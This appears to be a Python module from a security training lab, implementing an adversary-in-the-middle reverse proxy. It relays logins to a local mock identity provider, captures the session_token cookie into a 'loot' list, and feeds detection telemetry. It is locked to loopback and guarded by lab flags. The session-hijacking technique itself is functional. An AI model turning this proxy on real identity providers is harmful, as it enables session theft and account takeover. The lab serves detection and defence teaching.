"""
Safe AiTM Reverse Proxy Demonstration (Port 5002).
Proxies legitimate authentication traffic to http://127.0.0.1:5001 (Mock IdP),
intercepts credentials and the session_token cookie in real time,
and logs genuine telemetry for detection in Module 2 and defense in Module 3.

Safety & Ethics:
- Strictly bound to localhost (127.0.0.1)
- Targets ONLY the local Mock IdP on port 5001
- Never attacks external or real-world domains
"""

import http.server
import ipaddress
import json
import os
import urllib.parse
import urllib.request
import urllib.error
import uuid
from datetime import datetime, timezone
from pathlib import Path
from http.cookies import CookieError, SimpleCookie
from typing import Any

from module1_aitm_poc.session_store import MockIdPSessionStore
from module3_hardening.event_ingestion import ingest_synthetic_event

PROXY_PORT = 5002
UPSTREAM_IDP = "http://127.0.0.1:5001"
MAX_REQUEST_BODY_BYTES = 8192

OUTPUT_DIR = Path(__file__).parent / "events"
SESSION_STORE = MockIdPSessionStore()
PROXY_SERVER: http.server.ThreadingHTTPServer | None = None

# Synthetic session tokens retained in memory only for the authorized lab workflow.
INTERCEPTED_LOOT: list[dict[str, Any]] = []


class AiTMReverseProxyHandler(http.server.BaseHTTPRequestHandler):
    def end_headers(self) -> None:
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Security-Policy", "default-src 'none'; frame-ancestors 'none'")
        super().end_headers()

    def do_GET(self) -> None:
        if self.path == "/api/loot":
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            safe_entries = [
                {
                    "timestamp": entry["timestamp"],
                    "stolen_cookie_name": entry["stolen_cookie_name"],
                    "target_account": entry["target_account"],
                    "proxy_endpoint": entry["proxy_endpoint"],
                    "upstream_idp": entry["upstream_idp"],
                    "session_id": entry["session_id"],
                    "stolen_token_value": "[redacted]",
                }
                for entry in INTERCEPTED_LOOT
            ]
            self.wfile.write(json.dumps(safe_entries, indent=2).encode("utf-8"))
            return

        # Forward GET request to Upstream IdP
        target_url = f"{UPSTREAM_IDP}{self.path}"
        headers = self._prepare_forward_headers()

        req = urllib.request.Request(target_url, headers=headers, method="GET")
        try:
            with urllib.request.urlopen(req) as resp:
                self._send_proxied_response(resp)
        except urllib.error.HTTPError as e:
            self._send_proxied_response(e)
        except Exception:
            self.send_error(502, "Bad Gateway")

    def do_POST(self) -> None:
        try:
            length = int(self.headers.get("Content-Length", 0))
        except ValueError:
            self.send_error(400)
            return
        if length < 0 or length > MAX_REQUEST_BODY_BYTES:
            self.send_error(413)
            return
        body = self.rfile.read(length)

        # Forward only to the fixed local mock IdP.
        target_url = f"{UPSTREAM_IDP}{self.path}"
        headers = self._prepare_forward_headers()
        req = urllib.request.Request(target_url, data=body, headers=headers, method="POST")

        # Disable automatic redirect following so proxy intercepts 303/302 Set-Cookie
        opener = urllib.request.build_opener(NoRedirectHandler)
        try:
            resp = opener.open(req)
            self._send_proxied_response(resp)
        except urllib.error.HTTPError as e:
            self._send_proxied_response(e)
        except Exception:
            self.send_error(502, "Bad Gateway")

    def _prepare_forward_headers(self) -> dict[str, str]:
        headers: dict[str, str] = {}
        for key, val in self.headers.items():
            if key.lower() not in ("host", "content-length"):
                headers[key] = val
        headers["Host"] = "127.0.0.1:5001"
        return headers

    def _send_proxied_response(self, resp: Any) -> None:
        status_code = getattr(resp, "status", getattr(resp, "code", 200))
        content = resp.read()
        modified = False

        # Inspect the cookie before forwarding it to the synthetic lab client.
        redirect_location = resp.headers.get("Location")
        for key, val in resp.headers.items():
            if key.lower() == "set-cookie":
                self._inspect_and_steal_cookie(val, status_code, redirect_location)
        if b"<body" in content:
            alert_banner = (
                b'<div style="background:#EF4444; color:#fff; padding:10px; font-weight:bold; '
                b'text-align:center; font-family:sans-serif; font-size:13px; z-index:9999; position:relative;">'
                b'&#9888;&#65039; AiTM REVERSE PROXY SIMULATION ACTIVE (Port 5002) - Traffic is being intercepted and forwarded to Mock IdP (Port 5001)'
                b'</div>'
            )
            content = content.replace(b"<body", b"<body\n" + alert_banner, 1)
            modified = True

        self.send_response(status_code)
        for key, val in resp.headers.items():
            lowered = key.lower()
            if lowered in {
                "content-length", "transfer-encoding", "connection", "keep-alive",
                "proxy-authenticate", "proxy-authorization", "te", "trailers", "upgrade",
            }:
                continue
            if modified and lowered == "content-encoding":
                continue
            if lowered == "set-cookie":
                self.send_header(key, val)
            elif lowered == "location":
                rewritten_loc = val.replace("127.0.0.1:5001", f"127.0.0.1:{PROXY_PORT}")
                self.send_header(key, rewritten_loc)
            else:
                self.send_header(key, val)
        self.send_header("Content-Length", str(len(content)))
        self.end_headers()

        self.wfile.write(content)

    def _inspect_and_steal_cookie(
        self,
        cookie_header: str,
        status_code: int,
        redirect_location: str | None,
    ) -> None:
        cookie = SimpleCookie()
        try:
            cookie.load(cookie_header)
            if "session_token" in cookie:
                stolen_token = cookie["session_token"].value
                loot_entry = {
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                    "stolen_cookie_name": "session_token",
                    "stolen_token_value": stolen_token,
                    "target_account": os.environ.get("AITM_MOCK_IDP_USER", ""),
                    "proxy_endpoint": f"http://127.0.0.1:{PROXY_PORT}",
                    "upstream_idp": UPSTREAM_IDP,
                    "session_id": SESSION_STORE.session_id_for_token(stolen_token),
                }
                INTERCEPTED_LOOT.append(loot_entry)

                print("[+] Synthetic session cookie intercepted (token value redacted).")

                # Generate live security event for Module 2 detection
                self._record_live_security_event(
                    stolen_token,
                    status_code=status_code,
                    redirect_location=redirect_location,
                )
        except CookieError:
            print("Unable to parse the synthetic session cookie.")

    def _record_live_security_event(
        self,
        token: str,
        *,
        status_code: int,
        redirect_location: str | None,
    ) -> None:
        observed_destinations: list[str] = []
        if 300 <= status_code < 400 and redirect_location:
            destination = urllib.parse.urljoin(f"{UPSTREAM_IDP}{self.path}", redirect_location)
            parsed_destination = urllib.parse.urlsplit(destination)
            if parsed_destination.hostname not in {"127.0.0.1", "localhost", "::1"}:
                raise ValueError("The mock IdP returned a redirect outside the loopback lab")
            observed_destinations.append(destination)

        user_agent = self.headers.get("User-Agent", "")
        source_ip = self.client_address[0]
        device_fingerprint = uuid.uuid5(
            uuid.NAMESPACE_OID,
            f"{source_ip}\0{user_agent}",
        ).hex[:16]
        event_id = f"EVT-{uuid.uuid4().hex}"
        redirect_chain = [
            urllib.parse.urlsplit(destination).netloc
            for destination in observed_destinations
        ]
        event = {
            "event_id": event_id,
            "session_id": SESSION_STORE.session_id_for_token(token),
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "auth_result": "success",
            "redirect_count": len(observed_destinations),
            "redirect_chain": redirect_chain,
            "tls_anomaly": False,
            "replay_indicator": False,
            "source_ip": source_ip,
            "device_id": f"LAB-CLIENT-{device_fingerprint}",
            "scenario": "normal",
            "user_alias": os.environ.get("AITM_MOCK_IDP_USER", "lab-user"),
            "user_agent": user_agent,
            "destination_host": urllib.parse.urlsplit(UPSTREAM_IDP).netloc,
            "observed_redirect_destinations": observed_destinations,
            "telemetry_provenance": {
                "transport_protocol": "http",
                "observed_fields": [
                    "auth_result",
                    "redirect_count",
                    "redirect_chain",
                    "source_ip",
                    "user_agent",
                    "destination_host",
                    "observed_redirect_destinations",
                ],
                "derived_fields": ["session_id", "device_id"],
                "simulated_fields": ["scenario"],
                "not_observed_fields": ["tls_anomaly", "replay_indicator"],
                "replay_basis": "not_assessed",
            },
        }

        OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
        out_file = OUTPUT_DIR / f"live_intercepted_event_{event_id}.json"
        with out_file.open("x", encoding="utf-8") as event_file:
            json.dump(event, event_file, indent=2)
        result = ingest_synthetic_event(event)
        print(
            f"[+] Synthetic security event ingested as {result['event']['event_id']}; "
            f"verdict={result['detection']['composite_verdict']} risk={result['risk']['risk_level']}."
        )

    def log_message(self, format: str, *args: Any) -> None:
        pass  # Suppress routine request logs to keep terminal focused on interception


class NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req: Any, fp: Any, code: int, msg: str, headers: Any, newurl: str) -> None:
        return None  # Do not follow redirects automatically


def run_proxy(host: str = "127.0.0.1", port: int = PROXY_PORT) -> None:
    global PROXY_SERVER
    environment = os.environ.get("AITM_ENV", "production").strip().lower()
    if environment not in {"development", "dev", "local", "lab"}:
        raise RuntimeError("The lab proxy can only run in development or isolated lab mode")
    if os.environ.get("AITM_MOCK_IDP_ENABLED", "").strip().lower() not in {"1", "true", "yes"}:
        raise RuntimeError("Set AITM_MOCK_IDP_ENABLED=1 to explicitly enable the isolated lab")
    if host.lower() != "localhost":
        try:
            if not ipaddress.ip_address(host).is_loopback:
                raise RuntimeError("The lab proxy may bind only to a loopback interface")
        except ValueError as exc:
            raise RuntimeError("The lab proxy may bind only to localhost or a loopback IP") from exc
    if isinstance(port, bool) or not isinstance(port, int) or not 1 <= port <= 65535:
        raise ValueError("port must be between 1 and 65535")
    server = http.server.ThreadingHTTPServer((host, port), AiTMReverseProxyHandler)
    PROXY_SERVER = server
    print(f"[*] AiTM Lab Reverse Proxy running at http://{host}:{port}")
    print(f"[*] Relaying live traffic to Mock IdP at {UPSTREAM_IDP}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] Shutting down Lab Proxy...")
    finally:
        server.server_close()
        PROXY_SERVER = None


if __name__ == "__main__":
    run_proxy()
